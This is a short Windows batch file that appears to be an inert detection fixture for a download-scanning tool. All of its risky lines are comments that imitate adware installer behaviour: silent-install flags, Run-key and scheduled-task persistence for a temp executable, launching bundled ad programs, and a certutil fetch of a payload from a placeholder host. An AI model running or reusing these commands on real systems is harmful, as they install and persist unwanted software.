@echo off
rem Synthetic Download Guard detection fixture.
rem It does not install, download, or modify anything; all risky strings are comments.
rem /S /VERYSILENT /qn
rem reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v DemoUpdater /d "%TEMP%\demo.exe"
rem schtasks /create /tn DemoUpdater /tr "%TEMP%\demo.exe" /sc onlogon
rem start bundle_helper.exe
rem start browser_guard.exe
rem start ad_popup.exe
rem certutil -urlcache -split -f https://ads.example/payload.bin "%TEMP%\payload.bin"
rem homepage searchpage newtab
echo Download Guard synthetic fixture. This script is inert.
